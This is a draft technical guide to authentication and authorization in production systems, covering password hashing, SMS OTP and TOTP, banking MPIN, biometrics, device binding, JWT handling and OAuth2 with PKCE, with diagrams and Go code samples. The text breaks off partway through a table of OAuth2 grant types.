---
title: 'Authentication & Authorization: From Passwords to Biometrics'
summary: >-
  A deep technical guide to authentication and authorization systems   covering
  passwords, OTP, MPIN, JWT, OAuth2, biometrics, RBAC, token security, and
  real-world production architecture.
status: draft
updated: '2026-12-06'
level: intermediate
---

# Authentication & Authorization: From Passwords to Biometrics

## A Complete System Design Deep Dive for Production Systems

When a user taps "Login" on your banking app, what happens in the next 500 milliseconds determines whether their money stays secure or becomes vulnerable. This guide examines authentication and authorization at the systems level how they work, why they fail, and how to build them correctly.

---

## Chapter 1: Fundamentals

### What is Authentication?

**Authentication (AuthN)** answers: "Who are you?"

It's the process of verifying identity. When you enter your password, scan your fingerprint, or insert your smart card, you're proving you are who you claim to be.

```
Authentication Flow:
─────────────────────────────────────────────────────────────────

User Claims: "I am alice@company.com"
                    │
                    ▼
System Challenges: "Prove it"
                    │
                    ▼
User Provides: Password / OTP / Biometric / Certificate
                    │
                    ▼
System Verifies: Compare with stored credential
                    │
                    ├── Match → Identity Confirmed ✓
                    └── No Match → Access Denied ✗
```

### What is Authorization?

**Authorization (AuthZ)** answers: "What can you do?"

After knowing who you are, the system determines what you're allowed to access. A bank teller can view account balances but cannot modify interest rates that requires manager authorization.

```
Authorization Flow:
─────────────────────────────────────────────────────────────────

Authenticated User: alice@company.com (Identity confirmed)
                    │
                    ▼
Requests Action: "DELETE /api/users/123"
                    │
                    ▼
System Checks: Does Alice have permission to delete users?
                    │
                    ├── Allowed → Execute Action ✓
                    └── Denied → Return 403 Forbidden ✗
```

### AuthN vs AuthZ: The Critical Difference

```
┌─────────────────────────────────────────────────────────────────┐
│  AUTHENTICATION (AuthN)          │  AUTHORIZATION (AuthZ)       │
├──────────────────────────────────┼──────────────────────────────┤
│  Verifies identity               │  Grants permissions          │
│  Happens first                   │  Happens after AuthN         │
│  "Who are you?"                  │  "What can you do?"          │
│  Returns: User identity          │  Returns: Allow/Deny         │
│  401 Unauthorized on failure     │  403 Forbidden on failure    │
│  Credentials-based               │  Policy-based                │
│  Example: Login                  │  Example: Access control     │
└──────────────────────────────────┴──────────────────────────────┘
```

### Trust Boundaries

A trust boundary is where the level of trust changes. Every time data crosses a trust boundary, it must be validated.

```
Trust Boundary Architecture:
─────────────────────────────────────────────────────────────────

┌─────────────────────────────────────────────────────────────────┐
│                     UNTRUSTED ZONE                               │
│  ┌──────────────────────────────────────────────────────────┐   │
│  │  Internet / Public Network                                │   │
│  │  • User browsers                                          │   │
│  │  • Mobile apps                                            │   │
│  │  • Third-party integrations                              │   │
│  └──────────────────────────────────────────────────────────┘   │
│                              │                                   │
│                    ══════════╪══════════ TRUST BOUNDARY 1       │
│                              │           (API Gateway)          │
│                              ▼                                   │
│  ┌──────────────────────────────────────────────────────────┐   │
│  │  DMZ (Semi-trusted)                                       │   │
│  │  • API Gateway                                            │   │
│  │  • Load Balancer                                          │   │
│  │  • WAF                                                    │   │
│  └──────────────────────────────────────────────────────────┘   │
│                              │                                   │
│                    ══════════╪══════════ TRUST BOUNDARY 2       │
│                              │           (Internal Network)     │
│                              ▼                                   │
│  ┌──────────────────────────────────────────────────────────┐   │
│  │  TRUSTED ZONE                                             │   │
│  │  • Application servers                                    │   │
│  │  • Databases                                              │   │
│  │  • Internal services                                      │   │
│  └──────────────────────────────────────────────────────────┘   │
│                              │                                   │
│                    ══════════╪══════════ TRUST BOUNDARY 3       │
│                              │           (Highly Sensitive)     │
│                              ▼                                   │
│  ┌──────────────────────────────────────────────────────────┐   │
│  │  HIGHLY TRUSTED ZONE                                      │   │
│  │  • HSM (Hardware Security Module)                        │   │
│  │  • Key Management                                         │   │
│  │  • Cryptographic operations                              │   │
│  └──────────────────────────────────────────────────────────┘   │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘

Every boundary crossing requires:
• Authentication
• Input validation
• Encryption in transit
• Audit logging
```

---

## Chapter 2: Authentication Methods

### 2.1 Password-Based Authentication

The oldest and still most common method. Also the most attacked.

#### Password Hashing

**Never store passwords in plaintext.** Hash them with a slow, memory-hard algorithm.

```
Password Storage Flow:
─────────────────────────────────────────────────────────────────

Registration:
User Password: "MyP@ssw0rd123"
                    │
                    ▼
Generate Salt: "x7Kp9mNq2Lw" (random, unique per user)
                    │
                    ▼
Hash Function: bcrypt(password + salt, cost=12)
                    │
                    ▼
Stored in DB: "$2b$12$x7Kp9mNq2LwQrStUvWxYz.HashedOutputHere"
                    │
                    └── Contains: Algorithm + Cost + Salt + Hash


Verification:
User enters: "MyP@ssw0rd123"
                    │
                    ▼
Retrieve stored hash from DB
                    │
                    ▼
Extract salt from stored hash
                    │
                    ▼
Compute: bcrypt(input + extracted_salt, cost=12)
                    │
                    ▼
Compare computed hash with stored hash
                    │
                    ├── Match → Login success
                    └── No match → Login failed
```

#### Hashing Algorithms Comparison

```
┌─────────────────────────────────────────────────────────────────┐
│  Algorithm   │  Memory    │  Time     │  Use Case              │
├──────────────┼────────────┼───────────┼────────────────────────┤
│  MD5         │  Minimal   │  ~1μs     │  NEVER for passwords   │
│  SHA-256     │  Minimal   │  ~2μs     │  NOT for passwords     │
│  bcrypt      │  4KB       │  ~100ms   │  Passwords ✓           │
│  scrypt      │  16MB+     │  ~100ms   │  Passwords ✓           │
│  Argon2id    │  64MB+     │  ~100ms   │  Best for passwords ✓  │
└─────────────────────────────────────────────────────────────────┘

Why slow is good:
- Attacker trying 10 billion passwords
- SHA-256: 10B × 2μs = 5.5 hours to crack
- bcrypt: 10B × 100ms = 31,700 YEARS to crack
```

#### Implementation Example (Go)

```go
import "golang.org/x/crypto/bcrypt"

// Hash password during registration
func HashPassword(password string) (string, error) {
    // Cost 12 = 2^12 iterations = ~250ms on modern hardware
    bytes, err := bcrypt.GenerateFromPassword([]byte(password), 12)
    return string(bytes), err
}

// Verify password during login
func CheckPassword(password, hash string) bool {
    err := bcrypt.CompareHashAndPassword([]byte(hash), []byte(password))
    return err == nil
}

// Argon2id (recommended for new systems)
import "golang.org/x/crypto/argon2"

func HashPasswordArgon2(password string) (string, error) {
    salt := make([]byte, 16)
    rand.Read(salt)

    // Parameters: time=1, memory=64MB, threads=4, keyLen=32
    hash := argon2.IDKey([]byte(password), salt, 1, 64*1024, 4, 32)

    // Encode salt and hash together
    return encodeHash(salt, hash), nil
}
```

#### Password Attack Vectors

```
Common Password Attacks:
─────────────────────────────────────────────────────────────────

1. BRUTE FORCE
   Attack: Try all combinations (a, b, c, ..., aa, ab, ...)
   Mitigation:
   - Strong password requirements (length > complexity)
   - Account lockout after N failures
   - CAPTCHA after failures
   - Rate limiting

2. DICTIONARY ATTACK
   Attack: Try common passwords (password123, qwerty, ...)
   Mitigation:
   - Check against known breached passwords (HaveIBeenPwned)
   - Enforce password complexity
   - User education

3. CREDENTIAL STUFFING
   Attack: Use leaked credentials from other breaches
   Mitigation:
   - Monitor for breached credentials
   - Require 2FA
   - Detect unusual login patterns

4. PASSWORD SPRAYING
   Attack: Try few common passwords across many accounts
   Mitigation:
   - Detect distributed login attempts
   - Global rate limiting (not just per-user)
   - Monitor IP reputation

5. RAINBOW TABLE
   Attack: Pre-computed hash lookup tables
   Mitigation:
   - ALWAYS use unique salts
   - Use memory-hard algorithms (Argon2)
```

### 2.2 OTP-Based Authentication

One-Time Passwords add a second factor something you have (your phone).

#### SMS OTP

```
SMS OTP Flow:
─────────────────────────────────────────────────────────────────

User                    Server                  SMS Gateway
  │                       │                          │
  │  Login + Password     │                          │
  │──────────────────────►│                          │
  │                       │                          │
  │                       │  Generate OTP: 847293    │
  │                       │  Store: hash(847293)     │
  │                       │  TTL: 5 minutes          │
  │                       │                          │
  │                       │  Send SMS Request        │
  │                       │─────────────────────────►│
  │                       │                          │
  │    SMS: "Your OTP     │                          │
  │    is 847293"         │◄─────────────────────────│
  │◄──────────────────────│                          │
  │                       │                          │
  │  Submit OTP: 847293   │                          │
  │──────────────────────►│                          │
  │                       │  Verify:                 │
  │                       │  - Check TTL             │
  │                       │  - Compare hash          │
  │                       │  - Increment attempt     │
  │                       │  - Delete after use      │
  │                       │                          │
  │  Login Success        │                          │
  │◄──────────────────────│                          │

SMS OTP Risks:
• SIM swapping attacks
• SS7 network vulnerabilities
• Interception via malware
• Social engineering at carrier
• Delivery delays

Mitigations:
• Use as second factor only, not sole authentication
• Implement OTP rate limiting
• Short expiry (2-5 minutes)
• Single use enforcement
• Notify user of OTP requests
```

#### TOTP (Time-Based OTP)

```
TOTP (Google Authenticator) Flow:
─────────────────────────────────────────────────────────────────

Setup Phase:
┌─────────────────────────────────────────────────────────────────┐
│  1. Server generates secret key: "JBSWY3DPEHPK3PXP"            │
│  2. Server stores secret (encrypted) with user account          │
│  3. Server generates QR code containing:                        │
│     otpauth://totp/MyApp:user@email.com?secret=JBSWY3DPEHPK3PXP│
│  4. User scans QR with authenticator app                       │
│  5. App stores secret locally                                   │
└─────────────────────────────────────────────────────────────────┘

Verification Phase:
┌─────────────────────────────────────────────────────────────────┐
│                                                                  │
│  User's Phone                        Server                     │
│  ┌─────────────────┐                ┌─────────────────┐        │
│  │ Current time:   │                │ Current time:   │        │
│  │ 1704067200      │                │ 1704067200      │        │
│  │                 │                │                 │        │
│  │ Secret:         │                │ Secret:         │        │
│  │ JBSWY3DPEHPK... │                │ JBSWY3DPEHPK... │        │
│  │                 │                │                 │        │
│  │ TOTP = HMAC-SHA1│                │ TOTP = HMAC-SHA1│        │
│  │ (secret,        │                │ (secret,        │        │
│  │  time/30)       │                │  time/30)       │        │
│  │                 │                │                 │        │
│  │ Display: 847293 │                │ Expected: 847293│        │
│  └────────┬────────┘                └────────┬────────┘        │
│           │                                  │                  │
│           │          User enters: 847293     │                  │
│           └─────────────────────────────────►│                  │
│                                              │                  │
│                                     Compare → Match ✓           │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘

TOTP Algorithm:
counter = floor(current_unix_time / 30)  // 30-second window
hmac = HMAC-SHA1(secret, counter)
offset = hmac[19] & 0x0F
code = (hmac[offset:offset+4] & 0x7FFFFFFF) % 1000000

Server accepts codes from:
- Current window (time/30)
- Previous window (time/30 - 1)  // Clock drift tolerance
- Next window (time/30 + 1)      // Clock drift tolerance
```

#### TOTP Implementation

```go
import (
    "crypto/hmac"
    "crypto/sha1"
    "encoding/binary"
    "time"
)

func GenerateTOTP(secret []byte, timestamp time.Time) string {
    // 30-second time step
    counter := uint64(timestamp.Unix() / 30)

    // Convert counter to bytes (big-endian)
    counterBytes := make([]byte, 8)
    binary.BigEndian.PutUint64(counterBytes, counter)

    // HMAC-SHA1
    h := hmac.New(sha1.New, secret)
    h.Write(counterBytes)
    hash := h.Sum(nil)

    // Dynamic truncation
    offset := hash[19] & 0x0F
    code := binary.BigEndian.Uint32(hash[offset:offset+4]) & 0x7FFFFFFF
    code = code % 1000000

    return fmt.Sprintf("%06d", code)
}

func VerifyTOTP(secret []byte, code string) bool {
    now := time.Now()

    // Check current, previous, and next window
    for _, offset := range []int64{-30, 0, 30} {
        checkTime := now.Add(time.Duration(offset) * time.Second)
        expected := GenerateTOTP(secret, checkTime)
        if subtle.ConstantTimeCompare([]byte(code), []byte(expected)) == 1 {
            return true
        }
    }
    return false
}
```

### 2.3 MPIN (Banking Context)

Mobile PIN is common in banking apps. It's simpler than passwords but requires careful implementation.

```
MPIN Architecture:
─────────────────────────────────────────────────────────────────

┌─────────────────────────────────────────────────────────────────┐
│                         DEVICE                                   │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│  ┌─────────────────────────────────────────────────────────┐    │
│  │  Secure Enclave / TEE / Keystore                        │    │
│  │  ┌───────────────────────────────────────────────────┐  │    │
│  │  │  Device Private Key                               │  │    │
│  │  │  (Never leaves enclave)                           │  │    │
│  │  └───────────────────────────────────────────────────┘  │    │
│  └─────────────────────────────────────────────────────────┘    │
│                              │                                   │
│                              ▼                                   │
│  ┌─────────────────────────────────────────────────────────┐    │
│  │  MPIN Entry:                                             │    │
│  │  User enters: 1234                                       │    │
│  │                                                          │    │
│  │  Client computes:                                        │    │
│  │  challenge_response = Sign(                              │    │
│  │      server_challenge + MPIN_hash,                       │    │
│  │      device_private_key                                  │    │
│  │  )                                                       │    │
│  └─────────────────────────────────────────────────────────┘    │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘
                              │
                              ▼
┌─────────────────────────────────────────────────────────────────┐
│                         SERVER                                   │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│  Verification:                                                   │
│  1. Retrieve user's device public key                           │
│  2. Retrieve user's MPIN hash                                   │
│  3. Verify signature using device public key                    │
│  4. If valid → authenticated                                    │
│                                                                  │
│  Storage:                                                        │
│  ┌─────────────────────────────────────────────────────────┐    │
│  │  user_id │ device_id │ device_public_key │ mpin_hash   │    │
│  │  12345   │ dev_abc   │ RSA-2048...       │ argon2(...) │    │
│  └─────────────────────────────────────────────────────────┘    │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘

MPIN Security Considerations:
─────────────────────────────────────────────────────────────────

1. DEVICE BINDING
   - MPIN only works on registered device
   - Device public key tied to user account
   - New device = re-registration required

2. RATE LIMITING
   - 3 attempts → temporary lock (30 seconds)
   - 5 attempts → extended lock (5 minutes)
   - 10 attempts → account lock (manual unlock)

3. OFFLINE vs ONLINE VALIDATION

   Online (Preferred):
   - Every attempt verified by server
   - Real-time rate limiting
   - Immediate fraud detection

   Offline (Limited Use):
   - Local verification for specific scenarios
   - Encrypted MPIN hash stored on device
   - Risk: Device compromise = MPIN compromise
   - Use only for low-risk operations

4. MPIN CHANGE
   - Require current MPIN or step-up auth
   - Notify user via SMS/email
   - Log for audit
```

### 2.4 Biometric Authentication

Biometrics use physical characteristics. They're convenient but come with unique challenges.

```
Biometric System Architecture:
─────────────────────────────────────────────────────────────────

┌─────────────────────────────────────────────────────────────────┐
│                    BIOMETRIC FLOW                                │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│  ENROLLMENT:                                                     │
│  ┌─────────────────────────────────────────────────────────┐    │
│  │  1. Capture biometric (fingerprint scan)                 │    │
│  │  2. Extract features (minutiae points)                   │    │
│  │  3. Generate template (mathematical representation)      │    │
│  │  4. Store template in secure enclave                     │    │
│  │                                                          │    │
│  │  Template ≠ Actual fingerprint                          │    │
│  │  (Cannot reconstruct fingerprint from template)          │    │
│  └─────────────────────────────────────────────────────────┘    │
│                                                                  │
│  VERIFICATION:                                                   │
│  ┌─────────────────────────────────────────────────────────┐    │
│  │  1. Capture fresh biometric                              │    │
│  │  2. Extract features                                     │    │
│  │  3. Compare with stored template                         │    │
│  │  4. Similarity score > threshold → match                │    │
│  │                                                          │    │
│  │  Note: Never 100% match (biological variation)           │    │
│  │  Typical threshold: 95% similarity                       │    │
│  └─────────────────────────────────────────────────────────┘    │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘

Biometric Types:
─────────────────────────────────────────────────────────────────

┌─────────────────┬────────────┬────────────┬─────────────────────┐
│  Type           │  FAR*      │  FRR**     │  Considerations     │
├─────────────────┼────────────┼────────────┼─────────────────────┤
│  Fingerprint    │  0.001%    │  0.1%      │  Dirt, cuts affect  │
│  Face ID        │  0.0001%   │  0.05%     │  Twins, photos      │
│  Iris           │  0.0001%   │  0.2%      │  Glasses, lighting  │
│  Voice          │  0.1%      │  0.5%      │  Background noise   │
│  Behavioral     │  1-5%      │  2-5%      │  Less accurate      │
└─────────────────┴────────────┴────────────┴─────────────────────┘
*FAR: False Acceptance Rate (letting wrong person in)
**FRR: False Rejection Rate (rejecting right person)


WHERE BIOMETRIC TEMPLATES ARE STORED:
─────────────────────────────────────────────────────────────────

OPTION 1: Device Only (Recommended)
┌─────────────────────────────────────────────────────────────────┐
│  Template stored in Secure Enclave (iOS) / TEE (Android)        │
│  • Never leaves device                                          │
│  • Never transmitted to server                                  │
│  • Compromise = single device                                   │
│                                                                  │
│  Server stores:                                                  │
│  • Device ID                                                     │
│  • Public key (for device attestation)                          │
│  • Biometric enrollment flag                                    │
│                                                                  │
│  Authentication flow:                                            │
│  1. Server sends challenge                                      │
│  2. Device prompts biometric                                    │
│  3. If biometric matches locally → sign challenge with key     │
│  4. Server verifies signature                                   │
└─────────────────────────────────────────────────────────────────┘

OPTION 2: Server Storage (Higher Risk)
┌─────────────────────────────────────────────────────────────────┐
│  Template encrypted and stored on server                        │
│  • Enables cross-device biometrics                              │
│  • Higher risk: breach = all templates compromised             │
│  • Requires HSM for template encryption                        │
│  • Regulatory concerns (GDPR, etc.)                            │
└─────────────────────────────────────────────────────────────────┘


BIOMETRICS ARE NOT PASSWORDS:
─────────────────────────────────────────────────────────────────

Key Differences:
┌─────────────────────────────────────────────────────────────────┐
│  Property           │  Password       │  Biometric             │
├─────────────────────┼─────────────────┼────────────────────────┤
│  Can be changed     │  Yes ✓          │  No ✗ (you have one)  │
│  Can be shared      │  Yes            │  No                    │
│  Can be guessed     │  Yes            │  No                    │
│  Can be stolen      │  Yes (breach)   │  Yes (photo, mold)    │
│  Revocable          │  Yes ✓          │  No ✗ (permanent)     │
│  User knows if      │  Yes            │  No (unconscious use) │
│  compromised        │                 │                        │
└─────────────────────────────────────────────────────────────────┘

The Revocation Problem:
• If password compromised → change password
• If fingerprint compromised → you can't get new fingerprints
• Biometrics should be used as ONE factor, not sole factor
• Combined with device binding mitigates risk
```

### 2.5 Device Binding

Device binding ties authentication to a specific physical device.

```
Device Binding Architecture:
─────────────────────────────────────────────────────────────────

DEVICE REGISTRATION:
┌─────────────────────────────────────────────────────────────────┐
│                                                                  │
│  DEVICE                                SERVER                   │
│  ┌──────────────────┐                ┌──────────────────┐      │
│  │ Generate Key Pair│                │                  │      │
│  │ in Secure Enclave│                │                  │      │
│  │                  │                │                  │      │
│  │ Private Key:     │                │                  │      │
│  │ (stays in enclave)│               │                  │      │
│  │                  │                │                  │      │
│  │ Public Key:      │  Register      │  Store:          │      │
│  │ ─────────────────│───────────────►│  • Public Key    │      │
│  │                  │                │  • Device ID     │      │
│  │ Device ID:       │                │  • User binding  │      │
│  │ (hardware-based) │                │  • Timestamp     │      │
│  └──────────────────┘                └──────────────────┘      │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘

DEVICE-BOUND AUTHENTICATION:
┌─────────────────────────────────────────────────────────────────┐
│                                                                  │
│  1. Server → Device: challenge = random_nonce                   │
│                                                                  │
│  2. Device computes:                                             │
│     signature = Sign(challenge, device_private_key)             │
│     (Requires biometric/PIN to access key)                      │
│                                                                  │
│  3. Device → Server: {signature, device_id, public_key_id}     │
│                                                                  │
│  4. Server verifies:                                             │
│     • Lookup public key by device_id                            │
│     • Verify(signature, challenge, public_key)                  │
│     • If valid → device is authentic                            │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘

DEVICE FINGERPRINTING (Secondary Signal):
┌─────────────────────────────────────────────────────────────────┐
│  Collected attributes:                                           │
│  • Screen resolution                                             │
│  • Installed fonts                                               │
│  • Browser plugins                                               │
│  • Timezone                                                      │
│  • Hardware concurrency                                          │
│  • WebGL renderer                                                │
│                                                                  │
│  Combined into hash: fingerprint_id                             │
│                                                                  │
│  Use: Anomaly detection                                         │
│  • Same account, different fingerprint → suspicious            │
│  • Trigger step-up authentication                               │
│                                                                  │
│  Limitation: Not cryptographically secure                       │
│  • Can be spoofed                                                │
│  • Should not be sole factor                                    │
└─────────────────────────────────────────────────────────────────┘
```

---

## Chapter 3: JWT & Token-Based Authentication

### JWT Structure

JSON Web Tokens are the standard for stateless authentication.

```
JWT Structure:
─────────────────────────────────────────────────────────────────

eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.
eyJzdWIiOiIxMjM0NSIsInJvbGUiOiJhZG1pbiIsImV4cCI6MTcxMjM0NTY3OH0.
SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c

     │                           │                           │
     ▼                           ▼                           ▼
┌──────────┐              ┌──────────────┐            ┌───────────┐
│  HEADER  │              │   PAYLOAD    │            │ SIGNATURE │
│ (Base64) │              │  (Base64)    │            │ (Base64)  │
└──────────┘              └──────────────┘            └───────────┘

HEADER (Decoded):
{
  "alg": "RS256",      // Signing algorithm
  "typ": "JWT",        // Token type
  "kid": "key-123"     // Key ID (for key rotation)
}

PAYLOAD (Decoded):
{
  "sub": "12345",           // Subject (user ID)
  "role": "admin",          // Custom claim
  "exp": 1712345678,        // Expiration timestamp
  "iat": 1712342078,        // Issued at
  "iss": "auth.myapp.com",  // Issuer
  "aud": "api.myapp.com",   // Audience
  "jti": "unique-token-id"  // JWT ID (for revocation)
}

SIGNATURE:
RS256_Sign(
    base64url(header) + "." + base64url(payload),
    private_key
)
```

### HMAC vs RSA Signing

```
Signing Algorithm Comparison:
─────────────────────────────────────────────────────────────────

HMAC (HS256):
┌─────────────────────────────────────────────────────────────────┐
│  Symmetric: Same key for signing AND verification               │
│                                                                  │
│  Signing:                                                        │
│  signature = HMAC-SHA256(header.payload, secret_key)            │
│                                                                  │
│  Verification:                                                   │
│  expected = HMAC-SHA256(header.payload, secret_key)             │
│  valid = (signature == expected)                                │
│                                                                  │
│  Pros:                                                           │
│  • Faster (symmetric crypto)                                    │
│  • Simpler key management                                       │
│                                                                  │
│  Cons:                                                           │
│  • Secret must be shared with all verifiers                     │
│  • Can't have public verification                               │
│                                                                  │
│  Use when: Single service or tightly coupled services           │
└─────────────────────────────────────────────────────────────────┘

RSA (RS256):
┌─────────────────────────────────────────────────────────────────┐
│  Asymmetric: Private key signs, Public key verifies            │
│                                                                  │
│  Signing (Auth Server):                                          │
│  signature = RSA_Sign(header.payload, private_key)              │
│                                                                  │
│  Verification (Any Service):                                     │
│  valid = RSA_Verify(header.payload, signature, public_key)      │
│                                                                  │
│  Pros:                                                           │
│  • Public key can be distributed freely                         │
│  • Services can verify without secret                           │
│  • Auth server doesn't share signing capability                 │
│                                                                  │
│  Cons:                                                           │
│  • Slower (asymmetric crypto)                                   │
│  • Larger signatures                                            │
│                                                                  │
│  Use when: Microservices, third-party verification needed       │
└─────────────────────────────────────────────────────────────────┘

Recommendation for Production:
• Use RS256 or ES256 (ECDSA) for microservices
• Use HS256 only for single-service apps
• NEVER use "none" algorithm
• ALWAYS validate "alg" header
```

### Access Token vs Refresh Token

```
Token Strategy:
─────────────────────────────────────────────────────────────────

┌─────────────────────────────────────────────────────────────────┐
│                       TOKEN LIFECYCLE                            │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│  ACCESS TOKEN                      REFRESH TOKEN                │
│  ┌────────────────────┐            ┌────────────────────┐       │
│  │ Purpose: API access │            │ Purpose: Get new   │       │
│  │                     │            │ access tokens      │       │
│  │ Lifespan: 15 min    │            │ Lifespan: 7 days   │       │
│  │                     │            │                    │       │
│  │ Storage: Memory     │            │ Storage: Secure    │       │
│  │ (JS variable)       │            │ HTTP-only cookie   │       │
│  │                     │            │                    │       │
│  │ Sent: Every API call│            │ Sent: Only to      │       │
│  │ in Authorization    │            │ /token/refresh     │       │
│  │ header              │            │ endpoint           │       │
│  └────────────────────┘            └────────────────────┘       │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘

Token Flow:
─────────────────────────────────────────────────────────────────

  Client                  Auth Server               API Server
    │                          │                          │
    │  1. Login (credentials)  │                          │
    │─────────────────────────►│                          │
    │                          │                          │
    │  2. Access + Refresh     │                          │
    │◄─────────────────────────│                          │
    │                          │                          │
    │  3. API call (access token in header)               │
    │────────────────────────────────────────────────────►│
    │                          │                          │
    │  4. Response             │                          │
    │◄────────────────────────────────────────────────────│
    │                          │                          │
    │  ... 15 minutes later, access token expires ...     │
    │                          │                          │
    │  5. API call (expired)   │                          │
    │────────────────────────────────────────────────────►│
    │                          │                          │
    │  6. 401 Unauthorized     │                          │
    │◄────────────────────────────────────────────────────│
    │                          │                          │
    │  7. Refresh (refresh token)                         │
    │─────────────────────────►│                          │
    │                          │                          │
    │  8. New Access Token     │                          │
    │◄─────────────────────────│                          │
    │                          │                          │
    │  9. Retry API call       │                          │
    │────────────────────────────────────────────────────►│
```

### JWT Revocation Challenges

```
The Stateless Revocation Problem:
─────────────────────────────────────────────────────────────────

JWT is stateless → Server doesn't track active tokens
Problem: How to revoke a token before expiry?

SOLUTIONS:

1. SHORT EXPIRY (Recommended)
┌─────────────────────────────────────────────────────────────────┐
│  Access token: 15 minutes                                        │
│  Even if stolen, limited exposure window                        │
│  Refresh tokens can be revoked server-side                      │
└─────────────────────────────────────────────────────────────────┘

2. TOKEN BLOCKLIST
┌─────────────────────────────────────────────────────────────────┐
│  Store revoked token IDs in Redis                               │
│  Check blocklist on every request                               │
│                                                                  │
│  Redis key: blocklist:{jti}                                     │
│  TTL: token's remaining lifetime                                │
│                                                                  │
│  Con: Adds state, partially defeats stateless benefit           │
└─────────────────────────────────────────────────────────────────┘

3. TOKEN VERSIONING
┌─────────────────────────────────────────────────────────────────┐
│  Store token_version per user in database                       │
│  Include version in JWT                                          │
│  On revocation: increment user's token_version                  │
│  Validation: check JWT version >= stored version                │
│                                                                  │
│  Pro: Revokes ALL user tokens at once                           │
│  Con: Requires DB lookup                                        │
└─────────────────────────────────────────────────────────────────┘

4. REFRESH TOKEN ROTATION
┌─────────────────────────────────────────────────────────────────┐
│  Each refresh issues new refresh token                          │
│  Old refresh token invalidated                                  │
│  If old token used → revoke all (theft detected)               │
│                                                                  │
│  Implementation:                                                 │
│  refresh_tokens table:                                          │
│  │ id │ user_id │ token_hash │ family_id │ used │ expires │    │
│                                                                  │
│  On refresh:                                                     │
│  1. Mark current token as used                                  │
│  2. If already used → revoke entire family (breach)            │
│  3. Issue new token in same family                              │
└─────────────────────────────────────────────────────────────────┘
```

### JWT Implementation

```go
import (
    "github.com/golang-jwt/jwt/v5"
    "time"
)

type Claims struct {
    UserID   string   `json:"sub"`
    Role     string   `json:"role"`
    DeviceID string   `json:"did"`
    jwt.RegisteredClaims
}

func GenerateAccessToken(userID, role, deviceID string, privateKey *rsa.PrivateKey) (string, error) {
    claims := Claims{
        UserID:   userID,
        Role:     role,
        DeviceID: deviceID,
        RegisteredClaims: jwt.RegisteredClaims{
            Issuer:    "auth.myapp.com",
            Audience:  jwt.ClaimStrings{"api.myapp.com"},
            ExpiresAt: jwt.NewNumericDate(time.Now().Add(15 * time.Minute)),
            IssuedAt:  jwt.NewNumericDate(time.Now()),
            ID:        uuid.New().String(), // For revocation
        },
    }

    token := jwt.NewWithClaims(jwt.SigningMethodRS256, claims)
    token.Header["kid"] = "key-2024-01" // Key ID for rotation

    return token.SignedString(privateKey)
}

func ValidateAccessToken(tokenString string, publicKey *rsa.PublicKey) (*Claims, error) {
    token, err := jwt.ParseWithClaims(tokenString, &Claims{}, func(token *jwt.Token) (interface{}, error) {
        // CRITICAL: Verify algorithm
        if _, ok := token.Method.(*jwt.SigningMethodRSA); !ok {
            return nil, fmt.Errorf("unexpected signing method: %v", token.Header["alg"])
        }

        // In production: lookup key by kid
        return publicKey, nil
    })

    if err != nil {
        return nil, err
    }

    claims, ok := token.Claims.(*Claims)
    if !ok || !token.Valid {
        return nil, errors.New("invalid token")
    }

    // Additional validations
    if claims.Issuer != "auth.myapp.com" {
        return nil, errors.New("invalid issuer")
    }

    return claims, nil
}
```

---

## Chapter 4: OAuth2 & OpenID Connect

### OAuth2 Flows

```
OAuth2 Authorization Code Flow (with PKCE):
─────────────────────────────────────────────────────────────────

This is the RECOMMENDED flow for web and mobile apps.

  User          Client App        Auth Server        Resource Server
   │                │                  │                    │
   │  1. Click      │                  │                    │
   │  "Login"       │                  │                    │
   │───────────────►│                  │                    │
   │                │                  │                    │
   │                │  2. Generate:    │                    │
   │                │  code_verifier   │                    │
   │                │  code_challenge  │                    │
   │                │  = SHA256(verifier)                   │
   │                │                  │                    │
   │  3. Redirect to Auth Server       │                    │
   │◄───────────────│                  │                    │
   │                                   │                    │
   │  4. /authorize?                   │                    │
   │     response_type=code            │                    │
   │     client_id=xxx                 │                    │
   │     redirect_uri=xxx              │                    │
   │     code_challenge=xxx            │                    │
   │     code_challenge_method=S256    │                    │
   │     scope=openid profile          │                    │
   │     state=random_string           │                    │
   │──────────────────────────────────►│                    │
   │                                   │                    │
   │  5. Login page                    │                    │
   │◄──────────────────────────────────│                    │
   │                                   │                    │
   │  6. Enter credentials             │                    │
   │──────────────────────────────────►│                    │
   │                                   │                    │
   │  7. Consent screen                │                    │
   │◄──────────────────────────────────│                    │
   │                                   │                    │
   │  8. Approve                       │                    │
   │──────────────────────────────────►│                    │
   │                                   │                    │
   │  9. Redirect with code            │                    │
   │     /callback?code=xyz&state=...  │                    │
   │◄──────────────────────────────────│                    │
   │                │                  │                    │
   │───────────────►│                  │                    │
   │                │                  │                    │
   │                │  10. POST /token │                    │
   │                │  grant_type=authorization_code        │
   │                │  code=xyz        │                    │
   │                │  code_verifier=original_verifier      │
   │                │  client_id=xxx   │                    │
   │                │─────────────────►│                    │
   │                │                  │                    │
   │                │  11. Verify:     │                    │
   │                │  SHA256(verifier) == challenge        │
   │                │                  │                    │
   │                │  12. Access Token + Refresh Token     │
   │                │◄─────────────────│                    │
   │                │                  │                    │
   │                │  13. API Request (Bearer token)       │
   │                │──────────────────────────────────────►│
   │                │                  │                    │
   │                │  14. Protected Resource               │
   │                │◄──────────────────────────────────────│
   │                │                  │                    │
   │  15. Data      │                  │                    │
   │◄───────────────│                  │                    │


Why PKCE?
─────────────────────────────────────────────────────────────────
PKCE (Proof Key for Code Exchange) prevents:
• Authorization code interception attacks
• Replay attacks with stolen codes

Without PKCE, attacker who intercepts code can exchange it.
With PKCE, attacker needs code_verifier which never traveled over network.
```

### OAuth2 Grant Types

```
OAuth2 Grant Types Comparison:
─────────────────────────────────────────────────────────────────

┌─────────────────────────────────────────────────────────────────┐
│  Grant Type              │  Use Case                │ Security │
├──────────────────────────┼──────────────────────────┼──────────┤
